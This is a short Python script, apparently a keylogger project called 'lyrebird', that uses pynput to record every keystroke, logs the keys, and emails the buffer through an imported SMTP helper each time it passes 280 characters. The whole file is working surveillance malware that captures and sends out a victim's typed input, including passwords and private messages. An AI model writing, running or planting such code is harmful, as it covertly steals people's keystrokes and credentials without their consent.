from pynput.keyboard import Key, Listener 
from util.smtp_mail import send_email
import logging
from util.logger_util import get_logger

logger = get_logger('lyrebird', level=logging.DEBUG)

keys = ''

def on_press(key):
    print(key)
    global keys, count 
    keys += str(key)
    # print(len(keys), keys)
    logger.info(keys)
    if len(keys) > 280:
        logger.info('Sent by email')
        send_email(keys)
        keys=''

try: 
    print('Listening the keys...')
    with Listener(on_press=on_press) as Listener:
        Listener.join()

except: 
    print("Key listener Stopped...")


if __name__ == '__main__':
    print("That's the wing function")

